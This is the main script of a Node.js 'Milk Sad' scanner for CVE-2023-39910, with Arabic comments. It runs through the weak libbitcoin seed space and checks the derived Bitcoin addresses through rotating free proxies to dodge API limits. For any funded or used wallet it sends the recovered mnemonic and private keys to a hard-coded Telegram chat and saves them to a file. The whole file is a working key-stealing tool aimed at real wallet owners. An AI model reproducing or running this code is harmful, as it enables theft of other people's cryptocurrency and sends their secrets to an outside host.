const fs      = require('fs');
const https   = require('https');
const http    = require('http');
const os      = require('os');
const { Worker } = require('worker_threads');
const { HttpsProxyAgent } = require('https-proxy-agent');
const { SocksProxyAgent } = require('socks-proxy-agent');

const TELEGRAM_TOKEN   = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = '5053683608';
const PROXYSCRAPE_KEY  = process.env.PAS_KEY;
const PROXY_FETCH_URL  = `https://api.proxyscrape.com/v3/free-proxy-list/get?request=displayproxies&proxy_format=protocolipport&format=text&apikey=${PROXYSCRAPE_KEY}&limit=10000`;
const PROXY_REFRESH_MS  = 60 * 1000; // تجديد كل دقيقة
const PROXY_LOW_THRESH  = 50;         // تجديد فوري عند نقص الـ pool
const PROGRESS_FILE    = './progress.json';
const PROGRESS_SAVE_MS = 30 * 1000;

// كل worker يولّد 80 بذرة × 3 أحجام = 240 محفظة × 3 عناوين = 720 عنوان → 8 chunks من 100
const NUM_WORKERS  = (os.cpus().length || 2);
const BATCH_SIZE   = 50;   // seeds per worker batch (async — كل الـ batch تُحسب بالتوازي)
const ADDR_CHUNK   = 200;  // addresses per Haskoin call (tested safe: 200)
const TIMEOUT_MS   = 8000;

let checked   = 0;
let addrTotal = 0;
let found     = 0;
const startTime = Date.now();

// نافذة منزلقة لحساب معدل لحظي (آخر 30 ثانية)
const RATE_WINDOW_MS = 30000;
const rateHistory = []; // { t, seeds, addrs }
function recordRate() {
  const now = Date.now();
  rateHistory.push({ t: now, seeds: Math.floor(checked / 3), addrs: addrTotal });
  // احذف الإدخالات القديمة خارج النافذة
  while (rateHistory.length > 1 && now - rateHistory[0].t > RATE_WINDOW_MS) rateHistory.shift();
}
function rollingRate() {
  if (rateHistory.length < 2) return { seedRate: '0.0', addrRate: '0.0' };
  const oldest = rateHistory[0];
  const newest = rateHistory[rateHistory.length - 1];
  const dt = Math.max(1, (newest.t - oldest.t) / 1000);
  return {
    seedRate: ((newest.seeds - oldest.seeds) / dt).toFixed(1),
    addrRate: ((newest.addrs - oldest.addrs) / dt).toFixed(1),
  };
}

// ── Progress ──────────────────────────────────────────────────────────────────
function loadProgress() {
  try { if (fs.existsSync(PROGRESS_FILE)) return JSON.parse(fs.readFileSync(PROGRESS_FILE, 'utf8')); }
  catch (_) {}
  return {};
}
function saveProgress(map) {
  try { fs.writeFileSync(PROGRESS_FILE, JSON.stringify(map, null, 2)); } catch (_) {}
}
const progressMap = loadProgress();

// ── Proxy Manager ─────────────────────────────────────────────────────────────
class ProxyManager {
  constructor() { this.pool = []; this.waiters = []; this.dead = new Set(); }

  load(list) {
    const fresh = list.map(s => s.trim()).filter(s => s && !this.dead.has(s));
    this.pool.push(...fresh);
    this._drain();
    console.log(`[proxy] pool: ${this.pool.length}`);
  }

  acquire() {
    return new Promise(r => {
      if (this.pool.length) return r(this.pool.shift());
      this.waiters.push(r);
    });
  }

  tryAcquire() {
    if (this.pool.length) return this.pool.shift();
    return null;
  }

  release(p) { if (!this.dead.has(p)) { this.pool.push(p); this._drain(); } }
  remove(p)  { this.dead.add(p); }
  _drain()   { while (this.waiters.length && this.pool.length) this.waiters.shift()(this.pool.shift()); }
  get size() { return this.pool.length; }
}

const pm = new ProxyManager();

function makeAgent(url) {
  return url.startsWith('socks')
    ? new SocksProxyAgent(url)
    : new HttpsProxyAgent(url, { rejectUnauthorized: false });
}

async function refreshProxies() {
  return new Promise(resolve => {
    https.get(PROXY_FETCH_URL, res => {
      let d = ''; res.on('data', c => d += c);
      res.on('end', () => { pm.load(d.trim().split('\n').filter(Boolean)); resolve(); });
    }).on('error', e => { console.error(`[proxy] refresh error: ${e.message}`); resolve(); });
  });
}

// ── Haskoin native batch balance ──────────────────────────────────────────────
// GET /btc/address/balances?addresses=addr1,addr2,...
// Response: [{ address, confirmed, unconfirmed, txs, received, utxo }]
// maxItemCount=200000 في Haskoin — لا حد عملي للعناوين
function haskoinGet(addrs, ag) {
  return new Promise((resolve, reject) => {
    const path = `/btc/address/balances?addresses=${encodeURIComponent(addrs.join(','))}`;
    const req  = https.request({
      hostname: 'api.haskoin.com', path, method: 'GET',
      headers: { 'Accept': 'application/json' }, agent: ag,
    }, res => {
      let raw = '';
      res.on('data', c => raw += c);
      res.on('end', () => {
        try {
          const parsed = JSON.parse(raw);
          if (!Array.isArray(parsed)) {
            reject(new Error(parsed.message || parsed.error || 'not array'));
            return;
          }
          // حوّل المصفوفة إلى map { address → data } لسهولة البحث
          const map = {};
          for (const item of parsed)
            map[item.address] = {
              final_balance:  item.confirmed,
              n_tx:           item.txs,
              total_received: item.received,
            };
          resolve(map);
        } catch { reject(new Error('parse error')); }
      });
    });
    req.on('error', reject);
    req.setTimeout(TIMEOUT_MS, () => req.destroy(new Error('timeout')));
    req.end();
  });
}

// ── Queue مركزي — يستخدم كل البروكسيات المتاحة بالتوازي الكامل ───────────────
// كل item: { chunk: string[], addrMap: Map }
const pendingChunks = [];
let   activeChecks  = 0;
let   errCount      = 0;

const sleep = ms => new Promise(r => setTimeout(r, ms));

let refreshing = false;
async function checkLoop() {
  while (true) {
    // تجديد فوري عند نقص الـ pool
    if (pm.size < PROXY_LOW_THRESH && !refreshing) {
      refreshing = true;
      console.log(`[proxy] pool منخفض (${pm.size}) — تجديد فوري...`);
      refreshProxies().finally(() => { refreshing = false; });
    }

    // إذا كان الـ pool فارغاً أو لا توجد مهام — انتظر قليلاً
    if (pendingChunks.length === 0 || pm.size === 0) {
      await sleep(20);
      continue;
    }

    // جلب أكبر عدد ممكن من الـ chunks بتوازٍ كامل
    const batch = [];
    while (pendingChunks.length > 0 && pm.size > 0) {
      const proxy = pm.tryAcquire();
      if (!proxy) break;
      const item = pendingChunks.shift();
      batch.push({ item, proxy });
    }

    if (batch.length === 0) { await sleep(5); continue; }

    activeChecks += batch.length;

    // أطلق كل الـ calls بالتوازي الكامل — لا await هنا
    for (const { item, proxy } of batch) {
      const ag = makeAgent(proxy);
      haskoinGet(item.chunk, ag)
        .then(result => {
          pm.release(proxy);
          activeChecks--;
          evaluateResult(result, item.addrMap).catch(() => {});
        })
        .catch(() => {
          pm.remove(proxy);
          activeChecks--;
          errCount++;
          // أعد الـ chunk للـ queue — لم تُفحص
          pendingChunks.push(item);
        });
    }

    // yield حتى لا يحجب event loop
    await sleep(1);
  }
}

// ── تقييم نتيجة Haskoin ───────────────────────────────────────────────────────
async function evaluateResult(data, addrMap) {
  for (const [addr, info] of Object.entries(data)) {
    const entry = addrMap.get(addr);
    if (!entry) continue;

    const { final_balance = 0, n_tx = 0, total_received = 0 } = info;
    const hasBalance  = final_balance > 0;
    const hasActivity = n_tx          > 0;
    if (!hasBalance && !hasActivity) continue;

    const { wallet, type } = entry;
    found++;

    const btcBalance  = final_balance  / 1e8;
    const btcReceived = total_received / 1e8;
    const tag = hasBalance ? '🔥 محفظة نشطة برصيد!' : '🕵️ نشاط سابق!';

    console.log(
      `\n${'═'.repeat(60)}\n` +
      `${tag}\n` +
      `📝 Mnemonic  : ${wallet.mnemonic}\n` +
      `🔑 WIF       : ${wallet.wif}\n` +
      `🔐 Hex Key   : ${wallet.privHex}\n` +
      `${'─'.repeat(60)}\n` +
      `📬 1 Legacy  : ${wallet.legacy}\n` +
      `📬 3 SegWit  : ${wallet.segwit}\n` +
      `📬 bc1 Native: ${wallet.nativeSegwit}\n` +
      `${'─'.repeat(60)}\n` +
      `📬 Hit (${type}): ${addr}\n` +
      `💎 Balance   : ${btcBalance.toFixed(8)} BTC\n` +
      `📤 Tx Count  : ${n_tx}\n` +
      `📥 Received  : ${btcReceived.toFixed(8)} BTC\n` +
      `${'═'.repeat(60)}\n`
    );

    telegram(
      `${tag}\n\n` +
      `📝 <b>Mnemonic:</b>\n<code>${wallet.mnemonic}</code>\n\n` +
      `🔑 <b>WIF:</b> <code>${wallet.wif}</code>\n` +
      `🔐 <b>Hex:</b> <code>${wallet.privHex}</code>\n\n` +
      `📬 <b>Legacy   (1...):</b> <code>${wallet.legacy}</code>\n` +
      `📬 <b>SegWit   (3...):</b> <code>${wallet.segwit}</code>\n` +
      `📬 <b>Native (bc1q...):</b> <code>${wallet.nativeSegwit}</code>\n\n` +
      `📬 <b>Hit (${type}):</b>\n<code>${addr}</code>\n\n` +
      `💎 Balance : <b>${btcBalance.toFixed(8)} BTC</b>\n` +
      `📤 Tx Count: ${n_tx}\n` +
      `📥 Received: ${btcReceived.toFixed(8)} BTC`
    );

    const raw  = fs.existsSync('./accounts.json') ? fs.readFileSync('./accounts.json') : '[]';
    const list = JSON.parse(raw);
    list.push({
      mnemonic: wallet.mnemonic, wif: wallet.wif, privHex: wallet.privHex,
      legacy: wallet.legacy, segwit: wallet.segwit, nativeSegwit: wallet.nativeSegwit,
      hitAddress: addr, hitType: type,
      finalBalance: btcBalance, nTx: n_tx, totalReceived: btcReceived,
    });
    fs.writeFileSync('./accounts.json', JSON.stringify(list, null, 2));
  }
}

// ── Telegram ──────────────────────────────────────────────────────────────────
function telegram(text) {
  const body = JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text, parse_mode: 'HTML' });
  const req  = https.request({
    hostname: 'api.telegram.org', path: `/bot${TELEGRAM_TOKEN}/sendMessage`, method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) },
  }, res => res.on('data', () => {}));
  req.on('error', () => {});
  req.write(body); req.end();
}

// ── Workers ───────────────────────────────────────────────────────────────────
function handleWallets(wallets) {
  if (!wallets.length) return;
  checked += wallets.length;

  const addrMap = new Map();
  for (const w of wallets) {
    addrMap.set(w.legacy,       { wallet: w, type: 'P2PKH (legacy)' });
    addrMap.set(w.segwit,       { wallet: w, type: 'P2SH-P2WPKH (segwit)' });
    addrMap.set(w.nativeSegwit, { wallet: w, type: 'P2WPKH (native segwit)' });
  }

  const allAddrs = [...addrMap.keys()];
  addrTotal += allAddrs.length;

  // ضع كل chunk في الـ queue المركزي — checkLoop سيعالجها بأقصى توازٍ ممكن
  for (let i = 0; i < allAddrs.length; i += ADDR_CHUNK)
    pendingChunks.push({ chunk: allAddrs.slice(i, i + ADDR_CHUNK), addrMap });
}

let workerCounter = 0;
function spawnWorker() {
  const workerIndex = workerCounter++ % NUM_WORKERS;
  const savedSeed   = progressMap[String(workerIndex)];

  const w = new Worker('./worker.js', {
    workerData: { batchSize: BATCH_SIZE, workerIndex, totalWorkers: NUM_WORKERS, savedSeed },
    env: { ...process.env, UV_THREADPOOL_SIZE: '128' },
  });

  w.on('message', ({ wallets, seed, workerIdx }) => {
    progressMap[String(workerIdx)] = seed;
    handleWallets(wallets);
    w.postMessage('next'); // Worker يولّد باستمرار — الـ queue يتكفل بالفحص
  });

  w.on('error', err => { console.error(`[worker ${workerIndex}] error: ${err.message}`); spawnWorker(); });
  w.on('exit',  c   => { if (c !== 0) { console.error(`[worker ${workerIndex}] exited with code ${c}`); spawnWorker(); } });
}

// ── Progress save ─────────────────────────────────────────────────────────────
setInterval(() => saveProgress(progressMap), PROGRESS_SAVE_MS);
process.on('SIGTERM', () => { saveProgress(progressMap); process.exit(0); });
process.on('SIGINT',  () => { saveProgress(progressMap); process.exit(0); });

// ── Progress log ──────────────────────────────────────────────────────────────
setInterval(() => {
  recordRate();
  const elapsed  = Math.max(1, (Date.now() - startTime) / 1000 | 0);
  const seeds    = Math.floor(checked / 3);
  const { seedRate, addrRate } = rollingRate();
  const pct      = ((seeds / 4294967296) * 100).toFixed(6);
  console.log(
    `[${elapsed}s] Seeds: ${seeds.toLocaleString()} | Addrs: ${addrTotal.toLocaleString()} | ` +
    `Queue: ${pendingChunks.length} | Active: ${activeChecks} | Found: ${found} | ` +
    `${seedRate} seeds/s | ${addrRate} addr/s | Proxies: ${pm.size}`
  );
}, 5000);

// ── Web Server ────────────────────────────────────────────────────────────────
http.createServer((req, res) => {
  const elapsed  = Math.max(1, (Date.now() - startTime) / 1000 | 0);
  const seeds    = Math.floor(checked / 3);
  const { seedRate, addrRate } = rollingRate();
  const pct      = ((seeds / 4294967296) * 100).toFixed(6);

  const totalScanned = Object.entries(progressMap).reduce((sum, [idx, s]) => {
    const RANGE_SIZE  = Math.ceil(0x100000000 / NUM_WORKERS);
    const RANGE_START = Number(idx) * RANGE_SIZE;
    return sum + Math.max(0, s - RANGE_START);
  }, 0);

  if (req.url === '/stats') {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      seeds, totalScanned, addrs: addrTotal,
      found, seedRate, addrRate,
      queue: pendingChunks.length, active: activeChecks,
      proxies: pm.size, elapsed, pct,
    }));
    return;
  }

  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
  res.end(`<!DOCTYPE html><html><head><meta charset="utf-8">
<title>BTC Milk Sad Scanner</title>
<style>
body{background:#0d1117;color:#e6edf3;font-family:monospace;display:flex;align-items:center;justify-content:center;min-height:100vh;margin:0}
.box{background:#161b22;border:1px solid #30363d;border-radius:12px;padding:40px 60px;text-align:center}
h1{margin:0 0 4px;font-size:1.4rem;color:#f0883e}
.sub{font-size:.75rem;color:#8b949e;margin-bottom:28px}
.row{display:flex;gap:20px;justify-content:center;flex-wrap:wrap}
.card{background:#0d1117;border-radius:8px;padding:16px 24px}
.label{font-size:.7rem;color:#8b949e;margin-bottom:6px}
.value{font-size:1.7rem;font-weight:bold}
.orange{color:#f0883e}.green{color:#3fb950}.yellow{color:#d29922}.blue{color:#58a6ff}.purple{color:#bc8cff}.red{color:#f85149}
</style></head>
<body><div class="box">
<h1>₿ BTC Milk Sad Scanner — CVE-2023-39910</h1>
<div class="sub">libbitcoin bx seed · P2PKH / P2SH-P2WPKH / P2WPKH · 12/18/24 words · full 2³² space · Haskoin API</div>
<div class="row">
<div class="card"><div class="label">🌱 Seeds (جلسة)</div><div class="value orange" id="v-seeds">—</div></div>
<div class="card"><div class="label">📊 Seeds (إجمالي كل الجلسات)</div><div class="value purple" id="v-total">—</div></div>
<div class="card"><div class="label">₿ Addresses</div><div class="value blue" id="v-addrs">—</div></div>
<div class="card"><div class="label">🔥 Found</div><div class="value green" id="v-found">—</div></div>
<div class="card"><div class="label">⚡ Seeds/s</div><div class="value yellow" id="v-srate">—</div></div>
<div class="card"><div class="label">🔍 Addrs/s</div><div class="value orange" id="v-arate">—</div></div>
<div class="card"><div class="label">⏳ Queue</div><div class="value" id="v-queue">—</div></div>
<div class="card"><div class="label">🔄 Active</div><div class="value blue" id="v-active">—</div></div>
<div class="card"><div class="label">🌐 Proxies</div><div class="value blue" id="v-prox">—</div></div>
<div class="card"><div class="label">📈 Space</div><div class="value" id="v-pct">—</div></div>
<div class="card"><div class="label">⏱ Uptime</div><div class="value" id="v-up">—</div></div>
</div></div>
<script>
const LS_KEY = 'btc_scanner_progress';
function load() {
  try { return JSON.parse(localStorage.getItem(LS_KEY)) || {}; } catch(_) { return {}; }
}
function save(d) {
  try { localStorage.setItem(LS_KEY, JSON.stringify(d)); } catch(_) {}
}
function fmt(n) { return Number(n).toLocaleString(); }

async function tick() {
  try {
    const r = await fetch('/stats');
    const s = await r.json();

    // دمج تقدم الخادم مع ذاكرة المتصفح
    const ls = load();
    const grandTotal  = Math.max(s.totalScanned, ls.grandTotal  || 0);
    const grandFound  = Math.max(s.found,        ls.grandFound  || 0);
    save({ grandTotal, grandFound, updatedAt: Date.now() });

    document.getElementById('v-seeds').textContent  = fmt(s.seeds);
    document.getElementById('v-total').textContent  = fmt(grandTotal);
    document.getElementById('v-addrs').textContent  = fmt(s.addrs);
    document.getElementById('v-found').textContent  = grandFound;
    document.getElementById('v-srate').textContent  = s.seedRate;
    document.getElementById('v-arate').textContent  = s.addrRate;
    document.getElementById('v-queue').textContent  = fmt(s.queue);
    document.getElementById('v-active').textContent = s.active;
    document.getElementById('v-prox').textContent   = fmt(s.proxies);
    document.getElementById('v-pct').textContent    = s.pct + '%';
    document.getElementById('v-up').textContent     = s.elapsed + 's';
  } catch(_) {
    // الخادم متوقف — اعرض آخر قيم محفوظة
    const ls = load();
    if (ls.grandTotal) {
      document.getElementById('v-total').textContent = fmt(ls.grandTotal) + ' 💾';
      document.getElementById('v-found').textContent = ls.grandFound + ' 💾';
    }
  }
}
tick();
setInterval(tick, 5000);
</script>
</body></html>`);
}).listen(process.env.PORT || 5000, '0.0.0.0', () =>
  console.log(`Web server on port ${process.env.PORT || 5000}`)
);

// ── Boot ──────────────────────────────────────────────────────────────────────
(async () => {
  const resumed = Object.keys(progressMap).length > 0;
  console.log(resumed
    ? `[resume] استئناف: ${JSON.stringify(progressMap)}`
    : '[start] بداية جديدة من البذرة 0'
  );

  console.log('Fetching proxies...');
  await refreshProxies();
  setInterval(() => {
    if (!refreshing) refreshProxies();
  }, PROXY_REFRESH_MS);

  // ابدأ الـ queue loop قبل Workers
  checkLoop().catch(err => console.error('[checkLoop crash]', err.message));

  console.log(`Starting ${NUM_WORKERS} workers (batch=${BATCH_SIZE} seeds · chunk=${ADDR_CHUNK} addrs · timeout=${TIMEOUT_MS}ms)...`);
  for (let i = 0; i < NUM_WORKERS; i++) spawnWorker();
})();
